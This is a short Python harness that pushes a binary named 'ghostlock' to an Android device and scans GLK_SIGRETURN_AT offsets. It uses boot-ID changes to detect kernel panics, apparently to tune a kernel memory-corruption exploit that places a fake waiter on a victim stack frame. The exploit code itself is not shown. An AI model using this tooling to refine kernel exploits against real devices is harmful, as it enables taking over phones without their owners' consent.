"""Scan GLK_SIGRETURN_AT indices: SURVIVED means the 11-word waiter image landed
on the victim frame; DIED (panic) means it missed and waiter->lock stayed zero."""
import hashlib
import subprocess
import sys
import time

LOCAL = r"ghostlock-app\build\native\ghostlock"
H = hashlib.sha256(open(LOCAL, 'rb').read()).hexdigest()[:16]


def sh(cmd, timeout=400):
    try:
        return subprocess.run(["adb", "shell", cmd], capture_output=True, text=True, timeout=timeout)
    except subprocess.TimeoutExpired:
        return None


def wait_device(rounds=40):
    for _ in range(rounds):
        r = sh("true", 15)
        if r and r.returncode == 0:
            return True
        time.sleep(6)
    return False


def push_verify():
    for _ in range(5):
        subprocess.run(["adb", "push", LOCAL, "/data/local/tmp/glkZ"], capture_output=True)
        r = sh("sha256sum /data/local/tmp/glkZ | cut -c1-16", 60)
        if r and H in (r.stdout or ""):
            return True
        time.sleep(1)
    return False


def one(at):
    env = "GLK_NO_STAMP=1 GLK_SIGRETURN=1 GLK_SIGRETURN_AT=%s" % at
    inner = ("cd /data/local/tmp; chmod 755 glkZ; "
             "BB=$(cat /proc/sys/kernel/random/boot_id); "
             "%s timeout 120 ./glkZ --load-prebuilt-profile ./profile.bin > /dev/null 2>&1; "
             "echo BA=$(cat /proc/sys/kernel/random/boot_id)" % env)
    r = sh(inner, 260)
    out = (r.stdout if r else "") or ""
    bb = [l for l in out.splitlines() if l.startswith("BB=")]
    ba = [l for l in out.splitlines() if l.startswith("BA=")]
    if not (bb and ba):
        return "unknown"
    return "SURVIVED" if bb[0][3:] == ba[0][3:] else "DIED"


def main():
    indices = [int(x) for x in sys.argv[1:]] or [0, 4, 8, 12]
    if not wait_device():
        print("no device")
        return 1
    if not push_verify():
        print("push verify failed")
        return 2
    hits = []
    for at in indices:
        res = one(at)
        print("at=%-3d -> %s" % (at, res), flush=True)
        if res == "SURVIVED":
            hits.append(at)
        elif res == "DIED":
            time.sleep(18)
            wait_device()
    print("hits:", hits)
    return 0


if __name__ == "__main__":
    sys.exit(main())
